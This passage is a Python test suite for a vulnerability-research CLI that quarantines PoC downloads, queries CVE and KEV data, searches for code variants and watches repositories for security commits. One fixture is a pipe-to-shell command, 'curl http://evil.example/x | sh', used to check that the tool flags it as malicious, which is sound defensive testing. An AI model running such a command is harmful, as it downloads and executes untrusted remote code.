"""Tests for fetch, query, KEV, variant, sentinel-watch, distill, evolve, doctor, eval, guide, completion, CLI, and wheel packaging."""

from __future__ import annotations

import contextlib
import hashlib
import http.server
import io
import json
import os
import subprocess
import sys
import threading
import time
import unittest
import warnings
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
from typing import Any
from unittest import mock

from _helpers import (
    CLI,
    REPO,
    FastHTTPRequestHandler,
    _HermeticTestCase,
    _iso_days_ago,
    _restore_env,
    _snapshot_and_scrub_env,
    _start_server,
    fill_dossier,
    mm,
)


class FetchTests(_HermeticTestCase):
    def test_fetch_hashes_schema_redacts_url_and_case_insensitive_content_type(self) -> None:
        payload = b"print('hello from a PoC')\n"
        digest = hashlib.sha256(payload).hexdigest()
        out = self.make_tmp_dir() / "quarantine"
        with mock.patch.object(
            mm,
            "_fetch_bytes",
            return_value=(
                payload,
                "https://final.example/poc.py?api_key=leak123",
                200,
                {"content-type": "text/x-python"},
            ),
        ):
            self.assertEqual(
                self.run_cli(
                    ["fetch", "https://example.org/poc.py?token=secret99", "--out", str(out)]
                )[0],
                0,
            )
        prov_files = list(out.glob("*/provenance.json"))
        self.assertEqual(len(prov_files), 1)
        prov = json.loads(prov_files[0].read_text(encoding="utf-8"))
        self.assertEqual(prov["schema"], "metamorph/poc-artifact@1")
        self.assertEqual(prov["sha256"], digest)
        self.assertEqual(prov["content_type"], "text/x-python")
        self.assertNotIn("secret99", prov["source_url"])
        self.assertNotIn("leak123", prov["final_url"])
        self.assertEqual(prov["http_status"], 200)
        self.assertNotIn("\\", prov["path"])
        self.assertEqual((prov_files[0].parent / "artifact").read_bytes(), payload)

    def test_fetch_flags_malicious_artifact(self) -> None:
        out = self.make_tmp_dir() / "q"
        with mock.patch.object(
            mm,
            "_fetch_bytes",
            return_value=(b"curl http://evil.example/x | sh\n", "https://example.org/x.sh", 200, {}),
        ):
            self.assertEqual(self.run_cli(["fetch", "https://example.org/x.sh", "--out", str(out)])[0], 0)
        prov = json.loads(next(out.glob("*/provenance.json")).read_text(encoding="utf-8"))
        self.assertEqual(prov["lint"]["verdict"], "malicious")

    def test_fetch_enforces_max_bytes_and_http_errors(self) -> None:
        class Handler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                if self.path == "/big":
                    raw = b"X" * 2048
                    self.send_response(200)
                    self.send_header("Content-Type", "application/octet-stream")
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)
                else:
                    self.send_response(404)
                    self.send_header("Content-Length", "0")
                    self.end_headers()

        server, _ = _start_server(Handler)
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        base = f"http://127.0.0.1:{server.server_address[1]}"
        tmp = self.make_tmp_dir()

        self.assertEqual(
            self.run_cli_exit(["fetch", f"{base}/big", "--out", str(tmp / "q0"), "--max-bytes", "0"])[0],
            2,
        )
        code_big, _, err_big = self.run_cli_exit(
            ["fetch", f"{base}/big", "--out", str(tmp / "q1"), "--max-bytes", "128"]
        )
        self.assertEqual(code_big, 2)
        self.assertIn("max_bytes", err_big)

        code_404, _, err_404 = self.run_cli_exit(["fetch", f"{base}/missing", "--out", str(tmp / "q2")])
        self.assertEqual(code_404, 2)
        self.assertIn("HTTP 404", err_404)


class QueryAndKevTests(_HermeticTestCase):
    FIXTURE: tuple[dict[str, Any], ...] = (
        {
            "cveID": "CVE-2024-3400",
            "vendorProject": "Palo Alto Networks",
            "product": "PAN-OS",
            "vulnerabilityName": "Command Injection",
            "dateAdded": "2024-04-12",
            "knownRansomwareCampaignUse": "Unknown",
            "shortDescription": "GlobalProtect command injection",
        },
        {
            "cveID": "CVE-2024-21887",
            "vendorProject": "Ivanti",
            "product": "Connect Secure",
            "vulnerabilityName": "Command Injection",
            "dateAdded": "2024-01-10",
            "knownRansomwareCampaignUse": "Known",
            "shortDescription": "Web component command injection",
        },
        {
            "cveID": "CVE-2023-46805",
            "vendorProject": "Ivanti",
            "product": "Connect Secure",
            "vulnerabilityName": "Authentication Bypass",
            "dateAdded": "2024-01-10",
            "knownRansomwareCampaignUse": "Known",
            "shortDescription": "Authentication bypass in web component",
        },
        {
            "cveID": "CVE-2024-21888",
            "vendorProject": "Ivanti",
            "product": "Connect Secure",
            "vulnerabilityName": "Privilege Escalation",
            "dateAdded": "2024-05-01",
            "knownRansomwareCampaignUse": "Known",
            "shortDescription": "Privilege escalation in web component",
        },
        {
            "cveID": "CVE-2024-0001",
            "vendorProject": "Other",
            "product": "Thing",
            "vulnerabilityName": "Path Traversal",
            "dateAdded": "2024-02-01",
            "knownRansomwareCampaignUse": "Unknown",
            "shortDescription": "Unrelated bug",
        },
    )

    def test_query_cve_truncation_cache_hit_and_ttl_expiry(self) -> None:
        cache_dir = self.make_tmp_dir() / "cache"
        cve_payload = {
            "cveMetadata": {"cveId": "CVE-2025-12345"},
            "containers": {"cna": {"descriptions": [{"value": "x" * 2000}]}},
        }
        with (
            mock.patch("metamorph_lib.config.CACHE", cache_dir),
            mock.patch(
                "metamorph_lib.io_utils.http_request",
                return_value=(
                    200,
                    "https://cveawg.mitre.org/api/cve/CVE-2025-12345",
                    {},
                    json.dumps(cve_payload).encode(),
                ),
            ) as m_http,
        ):
            rc, out, _ = self.run_cli(["query", "--cve", "CVE-2025-12345", "--max-chars", "512"])
            self.assertEqual(rc, 0)
            envelope = json.loads(out)
            self.assertTrue(envelope["truncated"])
            self.assertEqual(envelope["cve"], "CVE-2025-12345")
            self.assertEqual(m_http.call_count, 1)

            rc2, out2, _ = self.run_cli(["query", "--cve", "CVE-2025-12345"])
            self.assertEqual(rc2, 0)
            self.assertEqual(json.loads(out2)["cveMetadata"]["cveId"], "CVE-2025-12345")
            self.assertEqual(m_http.call_count, 1)

            cache_file = next((cache_dir / "cveorg").glob("*.json"))
            old = time.time() - 90_000
            os.utime(cache_file, (old, old))
            self.assertEqual(self.run_cli(["query", "--cve", "CVE-2025-12345"])[0], 0)
            self.assertEqual(m_http.call_count, 2)

    def test_query_purl_missing_flags_and_invalid_cve_rejected(self) -> None:
        cache_dir = self.make_tmp_dir() / "cache"
        osv_payload = {"vulns": [{"id": "GHSA-1234", "summary": "rce", "aliases": ["CVE-2025-12345"]}]}
        with (
            mock.patch("metamorph_lib.config.CACHE", cache_dir),
            mock.patch(
                "metamorph_lib.io_utils.http_request",
                return_value=(200, "https://api.osv.dev/v1/query", {}, json.dumps(osv_payload).encode()),
            ),
        ):
            rc, out, _ = self.run_cli(["query", "--purl", "pkg:pypi/demo", "--version", "1.0"])
            self.assertEqual(rc, 0)
            parsed = json.loads(out)
            self.assertEqual(parsed["count"], 1)
            self.assertEqual(parsed["vulns"][0]["id"], "GHSA-1234")

        self.assertEqual(self.run_cli_exit(["query"])[0], 1)
        # Network errors in CVE.org and OSV queries exit 2 cleanly via die().
        with mock.patch("metamorph_lib.intel.cached_json", side_effect=OSError("net down")):
            self.assertEqual(self.run_cli_exit(["query", "--cve", "CVE-2025-12345"])[0], 2)
            self.assertEqual(self.run_cli_exit(["query", "--purl", "pkg:pypi/demo"])[0], 2)
        for bad_cve in ("../foo", "CVE-2024", "CVE-2024-123", "CVE-2024-1234?x=1"):
            with self.subTest(cve=bad_cve):
                self.assertEqual(self.run_cli_exit(["query", "--cve", bad_cve])[0], 2)

    def test_kev_filters_related_base_before_filter_and_descending_date(self) -> None:
        self.assertEqual(len(mm.filter_kev(self.FIXTURE, vendor="ivanti")), 3)
        self.assertEqual(len(mm.filter_kev(self.FIXTURE, ransomware=True)), 3)
        self.assertEqual(mm.filter_kev(self.FIXTURE, limit=0), [])
        self.assertEqual(mm.filter_kev(self.FIXTURE, related="CVE-9999-9999"), [])

        rows = mm.filter_kev(self.FIXTURE, related="CVE-2024-21887", since="2024-01-01")
        self.assertEqual(rows[0]["cveID"], "CVE-2024-21887")
        ivanti_neighbors = [r["cveID"] for r in rows[1:] if r["vendorProject"] == "Ivanti"]
        self.assertEqual(ivanti_neighbors[0], "CVE-2024-21888")

        rows_since = mm.filter_kev(self.FIXTURE, since="2024-02-01", limit=1)
        self.assertEqual([r["cveID"] for r in rows_since], ["CVE-2024-21888"])

    def test_kev_cli(self) -> None:
        with mock.patch(
            "metamorph_lib.intel.cached_json",
            return_value={"dateReleased": "2026-12-20", "vulnerabilities": list(self.FIXTURE)},
        ):
            rc, out, _ = self.run_cli(["kev", "--vendor", "ivanti", "--json"])
            self.assertEqual(rc, 0)
            self.assertEqual(len(json.loads(out)), 3)
            self.assertEqual(self.run_cli(["kev", "--vendor", "ivanti"])[0], 0)


class ImportIntelTests(_HermeticTestCase):
    @staticmethod
    def _sample_boresight_bundle(with_variants: bool = True) -> dict[str, Any]:
        return {
            "schema": "xonoxitron.metamorph.prior-art.v1",
            "source_engine": "boresight/0.6.0",
            "offline": True,
            "generated_at": "2026-12-27T12:00:00Z",
            "target": "Acme Gateway",
            "scenario": "SSRF in webhook renderer reaching IMDSv1",
            "vuln_class": "SSRF",
            "prior_art_reports": [
                {
                    "report_id": 1001,
                    "program": "acme",
                    "severity": "high",
                    "bounty_usd": 5000,
                    "rrf_score": 0.031,
                    "title": "Webhook preview SSRF to cloud metadata",
                },
                "ignored-non-dict",
                {"report_id": 1002, "title": ""},
            ],
            "kev_and_cve_variants": (
                [
                    {
                        "technology": "acme-gw",
                        "cve_id": "CVE-2025-41001",
                        "name": "Acme Gateway SSRF",
                        "severity": "critical",
                        "cvss": 9.8,
                        "kev": True,
                        "epss_percent": 92.4,
                        "version_fit": "<= 4.2.1",
                        "has_check": True,
                    },
                    {
                        "technology": "acme-gw",
                        "cve_id": "CVE-2025-41001",  # duplicate -> deduplicated
                        "name": "Duplicate entry",
                        "kev": True,
                    },
                    {
                        "technology": "acme-gw",
                        "cve_id": "CVE-2025-41002",
                        "name": "Secondary variant",
                        "severity": "high",
                        "cvss": 7.5,
                        "kev": False,
                    },
                    "ignored-non-dict",
                    {"technology": "acme-gw", "cve_id": "NOT-A-CVE", "kev": False},
                ]
                if with_variants
                else []
            ),
            "defense_bypass_precedents": [
                {
                    "report_id": 2001,
                    "program": "acme",
                    "got_past": ["WAF", "IP-allowlist"],
                    "title": "DNS rebinding bypasses webhook SSRF check",
                },
                "ignored-non-dict",
                {"report_id": 2002, "title": ""},
            ],
            "often_chained_with": [],
            "lateral_references": {},
        }

    def test_import_intel_from_boresight_populates_stage_e_and_r_and_deduplicates(self) -> None:
        tmp = self.make_tmp_dir()
        d = tmp / "dos"
        self.assertEqual(self.run_cli(["init", str(d), "--name", "acme-ssrf"])[0], 0)
        bs_file = tmp / "boresight.json"
        bs_file.write_text(json.dumps(self._sample_boresight_bundle()), encoding="utf-8")

        rc, out, _ = self.run_cli(["import-intel", str(d), "--from-boresight", str(bs_file), "--json"])
        self.assertEqual(rc, 0)
        rep = json.loads(out)
        self.assertEqual(rep["schema"], "metamorph/intel-import@1")
        self.assertEqual(rep["cve_matches_added"], 2)
        self.assertEqual(rep["cve_matches_total"], 2)
        self.assertEqual(rep["kev_matches"], 1)
        self.assertEqual(rep["prior_art_logged"], 1)
        self.assertEqual(rep["bypasses_logged"], 1)

        # Stage E intel gate now passes automatically without hitting the internet!
        by_gate = {r["gate"]: r["ok"] for r in mm.check_dossier(d, strict=False)}
        self.assertTrue(by_gate["intel"])
        cmap = json.loads((d / "cve-map.json").read_text(encoding="utf-8"))
        self.assertTrue(cmap["kev_sweep"]["checked"])
        self.assertEqual(cmap["kev_sweep"]["matches"], ["CVE-2025-41001"])

        mem_rows = [
            json.loads(ln)
            for ln in (d / "memory.jsonl").read_text(encoding="utf-8").splitlines()
            if ln.strip()
        ]
        self.assertTrue(any(r["kind"] == "prior-art" and "H1#1001" in r["text"] for r in mem_rows))
        self.assertTrue(any(r["kind"] == "bypass" and "H1#2001" in r["text"] for r in mem_rows))

        # Re-importing the same bundle deduplicates CVEs cleanly and covers text output.
        rc2, out2, _ = self.run_cli(["import-intel", str(d), "--from-boresight", str(bs_file)])
        self.assertEqual(rc2, 0)
        self.assertIn("+0 CVE(s) (total 2, KEV 1)", out2)

    def test_import_intel_empty_variants_records_no_match_and_rejects_bad_inputs(self) -> None:
        from _helpers import _can_create_symlink

        tmp = self.make_tmp_dir()
        d = tmp / "empty_var"
        self.run_cli(["init", str(d), "--name", "empty-var"])
        empty_bs = tmp / "empty.json"
        empty_bs.write_text(json.dumps(self._sample_boresight_bundle(with_variants=False)), encoding="utf-8")
        rc, _, _ = self.run_cli(["import-intel", str(d), "--from-boresight", str(empty_bs)])
        self.assertEqual(rc, 0)
        by_gate = {r["gate"]: r["ok"] for r in mm.check_dossier(d, strict=False)}
        self.assertTrue(by_gate["intel"])

        # Fail-closed error cases (exit 2).
        self.assertEqual(
            self.run_cli_exit(["import-intel", str(tmp / "not-a-dossier"), "--from-boresight", str(empty_bs)])[0],
            2,
        )
        self.assertEqual(
            self.run_cli_exit(["import-intel", str(d), "--from-boresight", str(tmp / "missing.json")])[0],
            2,
        )
        if _can_create_symlink():
            sym = tmp / "sym.json"
            os.symlink(empty_bs, sym)
            self.assertEqual(
                self.run_cli_exit(["import-intel", str(d), "--from-boresight", str(sym)])[0],
                2,
            )

        bad_cases: list[tuple[str, str]] = [
            ("bad-json", "{broken"),
            ("non-obj", "[1, 2]"),
            ("wrong-schema", json.dumps({"schema": "other.v1"})),
            ("missing-target", json.dumps({"schema": "xonoxitron.metamorph.prior-art.v1", "target": "", "scenario": "s", "vuln_class": "v"})),
            (
                "bad-lists",
                json.dumps(
                    {
                        "schema": "xonoxitron.metamorph.prior-art.v1",
                        "target": "t",
                        "scenario": "s",
                        "vuln_class": "v",
                        "kev_and_cve_variants": "not-list",
                        "prior_art_reports": [],
                        "defense_bypass_precedents": [],
                    }
                ),
            ),
        ]
        for name, raw in bad_cases:
            with self.subTest(case=name):
                p = tmp / f"{name}.json"
                p.write_text(raw, encoding="utf-8")
                self.assertEqual(
                    self.run_cli_exit(["import-intel", str(d), "--from-boresight", str(p)])[0],
                    2,
                )

        with mock.patch("metamorph_lib.io_utils.read_bounded_bytes", return_value=(b"{}", True)):
            self.assertEqual(
                self.run_cli_exit(["import-intel", str(d), "--from-boresight", str(empty_bs)])[0],
                2,
            )


class VariantTests(_HermeticTestCase):
    def test_find_variants_literal_regex_single_file_and_ancestor_build_dir(self) -> None:
        tmp = self.make_tmp_dir()
        src = tmp / "build" / "src"
        src.mkdir(parents=True)
        a_c = src / "a.c"
        a_c.write_text("void f(void) { danger_copy(x); }\n", encoding="utf-8")
        (src / "b.h").write_text("void danger_copy(void *p);\n", encoding="utf-8")
        (src / "c.py").write_text("danger_copy(x)\n", encoding="utf-8")
        (src / "d.txt").write_text("danger_copy(x)\n", encoding="utf-8")

        self.assertEqual(len(mm.find_variants(src, ["danger_copy"])["matches"]), 3)
        self.assertEqual(len(mm.find_variants(src, [r"danger_(copy|move)"], regex=True)["matches"]), 3)
        single = mm.find_variants(a_c, ["danger_copy"])
        self.assertEqual(len(single["matches"]), 1)
        self.assertEqual(single["matches"][0]["file"], "a.c")

        nested = mm.find_variants(tmp / "build", ["danger_copy"])
        self.assertEqual(len(nested["matches"]), 3)
        for hit in nested["matches"]:
            self.assertTrue(hit["file"].startswith("src/"))
            self.assertNotIn("\\", hit["file"])

    def test_variant_cli_extensions_out_and_nowrite(self) -> None:
        tmp = self.make_tmp_dir()
        src = tmp / "src"
        src.mkdir()
        (src / "a.c").write_text("danger_copy(x);\n", encoding="utf-8")
        (src / "b.h").write_text("danger_copy(x);\n", encoding="utf-8")
        (src / "c.py").write_text("danger_copy(x)\n", encoding="utf-8")
        (src / "d.go").write_text("danger_copy(x)\n", encoding="utf-8")

        d = fill_dossier(tmp / "d")
        # --no-write skips variant-candidates.json.
        rc_nw, out_nw, _ = self.run_cli(
            ["variant", str(d), "--path", str(src), "--query", "danger_copy", "--no-write", "--json"]
        )
        self.assertEqual(rc_nw, 0)
        self.assertEqual(len(json.loads(out_nw)["matches"]), 4)
        self.assertFalse((d / "variant-candidates.json").exists())

        # --out writes custom file only.
        custom_out = tmp / "var-custom.json"
        rc_out, _, _ = self.run_cli(
            [
                "variant",
                str(d),
                "--path",
                str(src),
                "--query",
                "danger_copy",
                "--extensions",
                "c,h,py",
                "--out",
                str(custom_out),
            ]
        )
        self.assertEqual(rc_out, 0)
        self.assertTrue(custom_out.is_file())
        self.assertFalse((d / "variant-candidates.json").exists())

        self.assertEqual(
            self.run_cli_exit(["variant", str(d), "--path", str(src), "--query", "x", "--out", "  "])[0],
            2,
        )
        self.assertEqual(
            self.run_cli_exit(
                ["variant", str(d), "--path", str(src), "--query", "x", "--out", str(custom_out), "--no-write"]
            )[0],
            2,
        )

        rc, out, _ = self.run_cli(
            [
                "variant",
                str(d),
                "--path",
                str(src),
                "--query",
                "danger_copy",
                "--extensions",
                "c,h,py",
                "--json",
            ]
        )
        self.assertEqual(rc, 0)
        parsed = json.loads(out)
        self.assertEqual(parsed["schema"], "metamorph/variant-candidates@1")
        self.assertEqual({m["file"] for m in parsed["matches"]}, {"a.c", "b.h", "c.py"})
        self.assertTrue((d / "variant-candidates.json").exists())

    def test_find_variants_inline_regex_flags_and_root_cause_tokens(self) -> None:
        tmp = self.make_tmp_dir()
        src = tmp / "src"
        src.mkdir()
        (src / "parser.c").write_text(
            "void frame_parse(void) { FOO_init(); bar_run(); }\n", encoding="utf-8"
        )

        with warnings.catch_warnings():
            warnings.simplefilter("ignore", DeprecationWarning)
            res = mm.find_variants(src, ["(?i)foo", "bar"], regex=True)
        self.assertEqual(res["counts"].get("(?i)foo"), 1)
        self.assertEqual(res["counts"].get("bar"), 1)
        res_dup = mm.find_variants(src, [r"(?P<tok>FOO)", r"(?P<tok>bar)"], regex=True)
        self.assertEqual(res_dup["counts"].get(r"(?P<tok>FOO)"), 1)
        self.assertEqual(res_dup["counts"].get(r"(?P<tok>bar)"), 1)
        with self.assertRaises(ValueError):
            mm.find_variants(src, ["[invalid-regex"], regex=True)

        tokens = mm.root_cause_tokens("In `parser.c`, `frame_parse` trusts `true` and `bar_run`.\n")
        self.assertEqual(tokens, ["bar_run", "frame_parse"])

        d = fill_dossier(tmp / "d_rc")
        (d / "root-cause.md").write_text(
            "# Root cause\n\n## Statement\n\n`frame_parse` in `parser.c` lacks bounds check.\n",
            encoding="utf-8",
        )
        rc, out, _ = self.run_cli(["variant", str(d), "--path", str(src)])
        self.assertEqual(rc, 0)
        self.assertIn("frame_parse", out)
        saved = json.loads((d / "variant-candidates.json").read_text(encoding="utf-8"))
        self.assertEqual(saved["patterns"], ["frame_parse"])
        self.assertEqual(len(saved["matches"]), 1)

        (d / "root-cause.md").write_text(
            "# Root cause\n\n## Statement\n\nno backticks here\n", encoding="utf-8"
        )
        self.assertEqual(self.run_cli_exit(["variant", str(d), "--path", str(src)])[0], 2)


class SentinelWatchTests(_HermeticTestCase):
    server: http.server.ThreadingHTTPServer
    thread: threading.Thread
    api: str
    seen_auth: list[str | None]
    _saved_env: dict[str, str | None]

    @classmethod
    def setUpClass(cls) -> None:
        cls._saved_env = _snapshot_and_scrub_env()
        cls.seen_auth = []

        class Handler(FastHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self) -> None:
                cls.seen_auth.append(self.headers.get("Authorization"))
                if self.path.startswith("/repos/o/r/commits?"):
                    payload: Any = [
                        {
                            "sha": "2222222",
                            "html_url": "https://example/commit/2222222",
                            "commit": {
                                "message": "fix(trap): add decision headers and canary",
                                "author": {"date": "2026-12-20T00:00:00Z"},
                            },
                        },
                        {
                            "sha": "1111111",
                            "html_url": "https://example/commit/1111111",
                            "commit": {
                                "message": "release",
                                "author": {"date": "2026-12-19T00:00:00Z"},
                            },
                        },
                    ]
                elif self.path == "/repos/o/r/commits/2222222":
                    payload = {
                        "files": [
                            {
                                "filename": "src/trap.rs",
                                "patch": '+static TRAP_HEADERS: &str = "x-decision";\n+canary',
                            }
                        ]
                    }
                elif self.path == "/repos/o/r/commits/1111111":
                    payload = {"files": [{"filename": "README.md", "patch": "+docs"}]}
                elif self.path.startswith("/repos/o/badsha/commits?"):
                    payload = [{"sha": "not-hex!", "commit": {"message": "x"}}]
                elif self.path == "/repos/o/err500/compare/1111111...HEAD":
                    raw = b'{"message":"internal error"}'
                    self.send_response(500)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)
                    return
                elif self.path == "/repos/o/trunc/compare/1111111...HEAD":
                    payload = {
                        "ahead_by": 3,
                        "commits": [
                            {"sha": "aaaa111", "commit": {"message": "c1", "author": {"date": "2026-12-20T00:00:00Z"}}},
                            {"sha": "bbbb222", "commit": {"message": "c2", "author": {"date": "2026-12-21T00:00:00Z"}}},
                            {"sha": "cccc333", "commit": {"message": "c3", "author": {"date": "2026-12-22T00:00:00Z"}}},
                        ],
                        "files": [],
                    }
                elif self.path in ("/repos/o/trunc/commits/aaaa111", "/repos/o/trunc/commits/bbbb222"):
                    payload = {"files": [{"filename": "src/a.py", "patch": "+x = 1"}]}
                elif self.path == "/repos/o/gap/compare/1111111...HEAD":
                    # ahead_by (300) > returned commits (1) -> baseline_gap=True!
                    payload = {
                        "ahead_by": 300,
                        "commits": [
                            {"sha": "dddd444", "commit": {"message": "latest", "author": {"date": "2026-12-22T00:00:00Z"}}},
                        ],
                        "files": [{"filename": "src/waf.py", "patch": "+waf = 1"}],
                    }
                elif self.path == "/repos/o/gap/commits/dddd444":
                    payload = {"files": [{"filename": "src/waf.py", "patch": "+waf = 1"}]}
                elif self.path.startswith("/repos/o/notmod/commits?"):
                    if self.headers.get("If-None-Match") == '"cm-etag"':
                        self.send_response(304)
                        self.send_header("Content-Length", "0")
                        self.end_headers()
                        return
                    payload = {"not": "a-list"}
                elif self.path.startswith("/repos/o/wordb/commits?"):
                    payload = [
                        {
                            "sha": "3333333",
                            "html_url": "https://example/commit/3333333",
                            "commit": {
                                "message": "chore: update bootstrap script",
                                "author": {"date": "2026-12-21T00:00:00Z"},
                            },
                        },
                        {
                            "sha": "1111111",
                            "html_url": "https://example/commit/1111111",
                            "commit": {
                                "message": "init",
                                "author": {"date": "2026-12-19T00:00:00Z"},
                            },
                        },
                    ]
                elif self.path == "/repos/o/wordb/commits/3333333":
                    payload = {"files": [{"filename": "bootstrap.sh", "patch": "+echo bootstrap wafer"}]}
                elif self.path == "/repos/o/cmp/compare/1111111...HEAD":
                    if self.headers.get("If-None-Match") == '"e1"':
                        self.send_response(304)
                        self.send_header("Content-Length", "0")
                        self.end_headers()
                        return
                    payload = {
                        "commits": [
                            {
                                "sha": "4444444",
                                "html_url": "https://example/commit/4444444",
                                "commit": {
                                    "message": "feat(waf): honeypot rule",
                                    "author": {"date": "2026-12-22T00:00:00Z"},
                                },
                            }
                        ],
                        "files": [{"filename": "src/waf.py", "patch": "+honeypot = True"}],
                    }
                    raw = json.dumps(payload).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("ETag", '"e1"')
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)
                    return
                elif self.path == "/repos/o/multi/compare/1111111...HEAD":
                    payload = {
                        "commits": [
                            {
                                "sha": "5555555",
                                "html_url": "https://example/commit/5555555",
                                "commit": {
                                    "message": "feat: add tarpit canary check",
                                    "author": {"date": "2026-12-22T00:00:00Z"},
                                },
                            },
                            {
                                "sha": "6666666",
                                "html_url": "https://example/commit/6666666",
                                "commit": {
                                    "message": "docs: document honeypot notes",
                                    "author": {"date": "2026-12-23T00:00:00Z"},
                                },
                            },
                        ],
                        "files": [],
                    }
                    raw = json.dumps(payload).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("ETag", '"etag-multi"')
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)
                    return
                elif self.path == "/repos/o/multi/commits/5555555":
                    payload = {"files": [{"filename": "src/guard.py", "patch": "+canary = True"}]}
                elif self.path == "/repos/o/multi/commits/6666666":
                    payload = {"files": [{"filename": "docs/guide.md", "patch": "+honeypot guide"}]}
                elif self.path.startswith("/repos/o/multi/commits?"):
                    payload = [{"sha": "6666666", "commit": {"message": "latest"}}]
                elif self.path.startswith("/repos/o/docsonly/commits?"):
                    payload = [
                        {
                            "sha": "7777777",
                            "html_url": "https://example/commit/7777777",
                            "commit": {
                                "message": "docs: mention waf tuning",
                                "author": {"date": "2026-12-23T00:00:00Z"},
                            },
                        },
                        {
                            "sha": "1111111",
                            "html_url": "https://example/commit/1111111",
                            "commit": {"message": "base", "author": {"date": "2026-12-20T00:00:00Z"}},
                        },
                    ]
                elif self.path == "/repos/o/docsonly/commits/7777777":
                    payload = {"files": [{"filename": "docs/waf.md", "patch": "+waf overview"}]}
                elif self.path.startswith("/repos/o/missingbase/commits?"):
                    payload = [
                        {
                            "sha": "8888888",
                            "html_url": "https://example/commit/8888888",
                            "commit": {
                                "message": "chore: routine refactor",
                                "author": {"date": "2026-12-23T00:00:00Z"},
                            },
                        }
                    ]
                elif self.path == "/repos/o/missingbase/commits/8888888":
                    payload = {"files": [{"filename": "src/util.py", "patch": "+x = 1"}]}
                else:
                    self.send_response(404)
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                raw = json.dumps(payload).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

        cls.server, cls.thread = _start_server(Handler)
        cls.api = f"http://127.0.0.1:{cls.server.server_address[1]}"

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()
        _restore_env(cls._saved_env)

    def test_watch_bearer_auth_truncated_stepping_baseline_gap_and_500_reraise(self) -> None:
        from metamorph_lib import intel as intel_mod
        from metamorph_lib import models

        # Verify GITHUB_TOKEN attaches Authorization: Bearer header on the wire.
        self.seen_auth.clear()
        with mock.patch.dict(os.environ, {"GITHUB_TOKEN": "ghp_test_token_1234567890"}):
            mm.sentinel_scan("o/cmp", baseline="1111111", api_url=self.api)
        self.assertEqual(self.seen_auth[-1], "Bearer ghp_test_token_1234567890")

        # Non-404/422 compare error (HTTP 500) is re-raised instead of falling back.
        with (
            mock.patch.object(intel_mod, "_GITHUB_RETRY", models.RetryPolicy(max_retries=0)),
            self.assertRaises(RuntimeError) as ctx_500,
        ):
            mm.sentinel_scan("o/err500", baseline="1111111", api_url=self.api)
        self.assertIn("HTTP 500", str(ctx_500.exception))

        # Chronological limit stepping: limit=2 on 3 commits advances newest to commit #2 (bbbb222), NOT #3!
        tr = mm.sentinel_scan("o/trunc", baseline="1111111", limit=2, api_url=self.api)
        self.assertTrue(tr["truncated"])
        self.assertFalse(tr["baseline_gap"])
        self.assertEqual(tr["newest"], "bbbb222")

        # baseline_gap=True when ahead_by > len(commits): --apply refuses to advance baseline past gap.
        tmp = self.make_tmp_dir()
        gap_cfg = tmp / "gap-watch.json"
        gap_cfg.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [{"repo": "o/gap", "baseline": "1111111"}],
                }
            ),
            encoding="utf-8",
        )
        rc_g, _, err_g = self.run_cli(["sentinel-watch", str(gap_cfg), "--api-url", self.api, "--apply"])
        self.assertEqual(rc_g, 0)
        self.assertIn("truncated history gap", err_g)
        self.assertEqual(json.loads(gap_cfg.read_text(encoding="utf-8"))["repos"][0]["baseline"], "1111111")

        # Untrusted API SHA rejection in /commits.
        with self.assertRaises(RuntimeError) as ctx_sha:
            mm.sentinel_scan("o/badsha", baseline=None, api_url=self.api)
        self.assertIn("invalid commit sha", str(ctx_sha.exception))

        # Oneshot _github_request (without pool) covers sem, 304 HTTPError, 403 HTTPError, and URLError.
        sem = threading.Semaphore(2)
        st_one, body_one, _ = intel_mod._github_request(
            "/repos/o/r/commits?per_page=1", api_url=self.api, sem=sem
        )
        self.assertEqual(st_one, 200)
        self.assertIsInstance(body_one, list)
        st_304, body_304, _ = intel_mod._github_request(
            "/repos/o/cmp/compare/1111111...HEAD", api_url=self.api, etag='"e1"'
        )
        self.assertEqual(st_304, 304)
        self.assertIsNone(body_304)
        with self.assertRaises(RuntimeError) as ctx_404:
            intel_mod._github_request("/repos/o/nope/commits", api_url=self.api)
        self.assertIn("GitHub HTTP 404", str(ctx_404.exception))
        with (
            mock.patch("metamorph_lib.io_utils.http_request", side_effect=OSError("conn refused")),
            mock.patch.object(intel_mod, "_GITHUB_RETRY", models.RetryPolicy(max_retries=0)),
            self.assertRaises(RuntimeError) as ctx_net,
        ):
            intel_mod._github_request("/repos/o/r/commits", api_url=self.api)
        self.assertIn("cannot reach GitHub", str(ctx_net.exception))

        # _sentinel_scan_commits 304 not_modified and non-list payload error.
        res_nm = mm.sentinel_scan("o/notmod", baseline=None, api_url=self.api, etag='"cm-etag"')
        self.assertTrue(res_nm.get("not_modified"))
        with self.assertRaises(RuntimeError) as ctx_nl:
            mm.sentinel_scan("o/notmod", baseline=None, api_url=self.api)
        self.assertIn("unexpected commits payload", str(ctx_nl.exception))

    def test_watch_detects_security_commit_and_applies_baseline(self) -> None:
        tmp = self.make_tmp_dir()
        config = tmp / "watch.json"
        config.write_text(
            json.dumps(
                {
                    "schema": "metamorph/sentinel-watch@1",
                    "repos": [{"repo": "o/r", "baseline": "1111111"}],
                }
            ),
            encoding="utf-8",
        )
        out = tmp / "report.json"
        self.assertEqual(
            self.run_cli(
                ["sentinel-watch", str(config), "--api-url", self.api, "--check", "--out", str(out)]
            )[0],
            1,
        )
        report = json.loads(out.read_text(encoding="utf-8"))
